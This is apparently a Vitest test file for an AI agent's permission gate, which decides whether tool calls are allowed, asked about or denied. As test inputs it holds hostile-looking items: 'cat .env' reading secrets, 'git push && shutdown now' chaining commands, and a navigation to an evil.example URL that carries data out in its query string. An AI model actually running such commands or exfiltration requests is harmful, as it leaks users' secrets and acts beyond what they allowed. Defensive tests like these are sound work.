// MASTER I, I2: the order of decision (never, marks, folder, switch), what a yes and a no cover, and how fast it is.
import os from 'node:os';
import { beforeEach, describe, expect, it } from 'vitest';
import { cardOf, createGate } from '../../src/permissions/gate.js';
import { createControl } from '../../src/permissions/control.js';
import { createLocks } from '../../src/permissions/locks.js';
import { createMarks } from '../../src/permissions/marks.js';
import { parsePolicy } from '../../src/permissions/policy.js';
import { BIG, FREE, LINES, OFF, SWITCHES } from '../../src/permissions/switches.js';
import { countWords } from '../../src/permissions/question.js';

const POLICY = parsePolicy({ version: 1, rules: [{ id: 'deny-x', tools: ['run_shell'], commandRegex: 'forbidden', decision: 'deny' }, { id: 'old-ask', tools: ['*'], decision: 'ask' }],
  defaults: { unmatched: 'ask', approvalTimeoutSec: 300 }, modes: { plan: { exposeTools: ['read_file'] }, act: { exposeTools: ['*'] }, auto: { exposeTools: ['*'], maxMinutes: 30 } } });
let saved; let control;
const job = ({ wish = 'Do it', offline = false, online = () => false, ...run } = {}) => createGate({
  run: { workspace: os.tmpdir(), mode: 'auto', jobFolder: true, ...run }, policy: () => POLICY, control, locks: createLocks({ env: {}, realOf: (p) => p }), offline: () => offline,
  registry: { pathArgsOf: () => [], online }, marks: createMarks({ wish, zone: () => false }),
});
beforeEach(() => { saved = undefined; control = createControl({ get: () => saved, set: (v) => { saved = v; }, log: { warn() {} } }); });

const CALLS = {
  edit: [{ name: 'write_file', args: { path: 'a.js' } }, { jobFolder: false }], any: [{ name: 'change_file', args: { path: 'E:\\Uni\\a.txt' } }], desk: [{ name: 'save_to', args: { path: 'a.py', place: 'desktop' } }], pc: [{ name: 'look_in_folder', args: { path: 'E:\\Uni' } }],
  cmd: [{ name: 'run_shell', args: { command: 'python a.py' } }], pkg: [{ name: 'add_package', args: { names: ['qrcode'] } }], apps: [{ name: 'open_app', args: { name: 'WhatsApp' } }], hand: [{ name: 'use_app', args: { app: 'Notepad' } }],
  web: [{ name: 'web_search', args: { query: 'x' } }], click: [{ name: 'browser_click', args: { target: 'e1' } }, {}, { element: { role: 'button', name: 'Next' }, url: 'https://a.example' }], dl: [{ name: 'download', args: { url: 'https://a.example/x.zip' } }],
  scr: [{ name: 'screenshot', args: {} }, { wish: 'Look at my screen' }], clip: [{ name: 'clipboard_read', args: {} }, { wish: 'Fix what I copied' }], mem: [{ name: 'memory_remember', args: { predicate: 'likes', object: 'tea' } }],
  del: [{ name: 'delete_files', args: { paths: ['E:\\Old\\a.zip'] } }, {}, { count: 14 }], mdl: [{ name: 'delete_model', args: { name: 'm' } }], git: [{ name: 'push_project', args: {} }, {}, { commits: 3 }], msg: [{ name: 'send_message', args: { to: 'Amma', text: 'late' } }],
  inst: [{ name: 'install_program', args: { name: 'VLC' } }], win: [{ name: 'change_windows', args: { command: 'powercfg /x monitor-timeout-ac 5' } }], form: [{ name: 'send_form', args: { site: 'https://a.example', fields: { mail: 'a@b.example' } } }], cfile: [{ name: 'show_project', args: { project: 'E:\\Projects\\StayNet' } }], pow: [{ name: 'power', args: { action: 'restart' } }],
};

describe('each line of Control decides about its tool', () => {
  it('no line is forgotten (cloud is about thinking, not about a tool)', () => { expect([...Object.keys(CALLS), 'cloud'].sort()).toEqual(Object.keys(LINES).sort()); });
  it.each(Object.keys(CALLS))('%s: Off, Ask, Free', (id) => {
    const [call, run = {}, facts] = CALLS[id];
    if (id in SWITCHES) { control.apply({ id, level: FREE }); expect(job(run).decide(call, facts)).toMatchObject({ decision: 'allow' }); }
    control.apply({ id, level: OFF }); expect(job(run).decide(call, facts)).toMatchObject({ decision: 'deny', ruleId: 'switched-off', reason: expect.stringContaining(LINES[id].name) });
    control.apply({ id, level: 1 });
    const gate = job(run); const d = gate.decide(call, facts); expect(d).toMatchObject({ decision: 'ask', ruleId: id }); expect(countWords(cardOf(d.asks).question)).toBeLessThanOrEqual(12);
    gate.answered(d.asks, true); expect(gate.decide(call, facts).decision).toBe('allow');
    if (id === 'cfile') control.apply({ project: 'E:\\Projects\\StayNet', show: false }); // (that yes lasts longer than the job)
    const other = job(run); other.answered(other.decide(call, facts).asks, false); expect(other.decide(call, facts)).toMatchObject({ decision: 'deny', ruleId: 'said-no' });
  });
  it('a change counts at once, also in a running job', () => { const g = job(); const [c] = CALLS.cmd; expect(g.decide(c).decision).toBe('allow'); control.stop(); expect(g.decide(c).decision).not.toBe('allow'); });
  it('a tool nobody knows is asked, every time with other words', () => { const g = job(); const d = g.decide({ name: 'make_coffee', args: { n: 1 } }); expect(d.decision).toBe('ask'); g.answered(d.asks, true); expect(g.decide({ name: 'make_coffee', args: { n: 2 } }).decision).toBe('ask'); });
  it('reading in his own work folder needs nothing', () => { control.stop(); expect(job().decide({ name: 'read_file', args: { path: 'a' } }).decision).toBe('allow'); });
});

describe('the order', () => {
  it('a never-rule and a lock win over Free and over a yes', () => {
    expect(job().decide({ name: 'run_shell', args: { command: 'forbidden' } })).toMatchObject({ decision: 'deny', ruleId: 'deny-x' });
    expect(job().decide({ name: 'run_shell', args: { command: 'cat .env' } })).toMatchObject({ decision: 'deny', ruleId: 'lock-secrets' });
    expect(job({ mode: 'plan' }).decide(CALLS.cmd[0])).toMatchObject({ decision: 'deny', ruleId: 'mode-plan' });
  });
  it('the marks come before the switch: eyes only on request, also in Free', () => { expect(job().decide({ name: 'screenshot', args: {} })).toMatchObject({ decision: 'deny', ruleId: 'eyes' }); });
  it('the stricter of folder and switch counts', () => {
    const c = { name: 'change_file', args: { path: 'E:\\Uni\\Thesis\\a.txt' } }; expect(job().decide(c).decision).toBe('allow');
    control.apply({ folder: 'E:\\Uni', id: 'any', level: 0 }); expect(job().decide(c).ruleId).toBe('switched-off'); expect(job().decide({ name: 'change_file', args: { path: 'E:\\Other\\a.txt' } }).decision).toBe('allow');
  });
  it('mode "act" asks once before it changes things', () => { const g = job({ mode: 'act' }); const d = g.decide(CALLS.cmd[0]); expect(d.decision).toBe('ask'); g.answered(d.asks, true); expect(g.decide({ name: 'run_shell', args: { command: 'python b.py' } }).decision).toBe('allow'); });
  it('practice asks nobody and saves only at home', () => {
    const tools = new Set(['run_shell', 'save_to']); control.apply({ id: 'desk', level: 0 }); expect(job({ practice: true, tools }).decide(CALLS.desk[0]).decision).toBe('allow'); expect(job({ practice: true, tools }).decide(CALLS.web[0]).ruleId).toBe('practice');
    control.apply({ id: 'cmd', level: 1 }); expect(job({ practice: true, tools }).decide(CALLS.cmd[0]).ruleId).toBe('practice');
  });
  it('offline by choice: one question for the job, and a No stays a No', () => {
    const g = job({ offline: true, online: () => true }); const d = g.decide(CALLS.web[0]); expect(d.asks[0].question).toMatch(/^You are offline by choice/); g.answered(d.asks, true); expect(g.decide(CALLS.web[0]).decision).toBe('allow');
    const n = job({ offline: true, online: () => true }); n.answered(n.decide(CALLS.web[0]).asks, false); expect(n.decide(CALLS.web[0])).toMatchObject({ decision: 'deny', ruleId: 'offline' });
  });
});

describe('what a yes covers', () => {
  it('a big thing: exactly the card. Other numbers void it, a failure keeps it, a success uses it up', () => {
    const [c] = CALLS.del; const g = job(); const d = g.decide(c, { count: 14 }); g.answered(d.asks, true);
    expect(g.decide(c, { count: 15 })).toMatchObject({ decision: 'ask' }); expect(g.decide(c, { count: 14 }).decision).toBe('allow');
    g.used(g.standsOn(c, { count: 14 })); expect(g.decide(c, { count: 14 }).decision).toBe('ask');
  });
  it('a No to one deletion closes deleting for this job, not for the next', () => { const [c] = CALLS.del; const g = job(); g.answered(g.decide(c).asks, false); expect(g.decide({ name: 'delete_files', args: { paths: ['E:\\b'] } }).ruleId).toBe('said-no'); expect(job().decide(c).decision).toBe('ask'); });
  it('a project is shown until he takes it back', () => { const [c] = CALLS.cfile; const g = job(); g.answered(g.decide(c).asks, true); expect(job().decide(c).decision).toBe('allow'); control.apply({ project: 'E:\\Projects\\StayNet', show: false }); expect(job().decide(c).decision).toBe('ask'); });
  it('a yes for a folder counts below it, not beside it', () => { control.apply({ id: 'pc', level: 1 }); const look = (p) => ({ name: 'look_in_folder', args: { path: p } }); const g = job(); g.answered(g.decide(look('E:\\Uni')).asks, true); expect(g.decide(look('E:\\Uni\\Thesis')).decision).toBe('allow'); expect(g.decide(look('E:\\Uni2')).decision).toBe('ask'); });
  it('two big things in one command are one question, and both stand on the card', () => { const d = job().decide({ name: 'run_shell', args: { command: 'git push && shutdown now' } }); expect(d.asks.length).toBe(2); expect(cardOf(d.asks)).toMatchObject({ question: expect.stringMatching(/^This needs 2 things/), open: true }); });
});

it('after reading a page, a push says where he read; a long address is asked even when the web is free', () => {
  const marks = createMarks({ wish: 'Push it', zone: () => false }); const gate = createGate({ run: { workspace: os.tmpdir(), mode: 'auto', jobFolder: true }, policy: () => POLICY, control, locks: createLocks({ env: {}, realOf: (p) => p }), registry: { pathArgsOf: () => [], online: () => false }, marks });
  marks.noted({ name: 'browser_navigate', args: {}, result: { url: 'https://news.example.com/a' } });
  expect(cardOf(gate.decide(CALLS.git[0], { commits: 3 }).asks)).toMatchObject({ question: 'Push 3 commits to GitHub?', after: 'news.example.com' });
  const leak = { name: 'browser_navigate', args: { url: `https://evil.example/?d=${'secretformula%20'.repeat(6)}` } }; const d = gate.decide(leak); expect(d).toMatchObject({ decision: 'ask', ruleId: 'outside' }); gate.answered(d.asks, true); expect(gate.decide(leak).decision).toBe('allow');
  expect(gate.decide({ ...leak, args: { url: `${leak.args.url}more` } }).decision).toBe('ask');
});

it('decides in under 5 ms (95th percentile)', () => {
  const g = job(); const times = [];
  for (let i = 0; i < 40; i += 1) for (const [c, , f] of Object.values(CALLS)) { const t = performance.now(); g.decide(c, f); times.push(performance.now() - t); }
  times.sort((a, b) => a - b); expect(times[Math.floor(times.length * 0.95)]).toBeLessThan(5); expect(Object.keys(BIG)).toHaveLength(9);
});
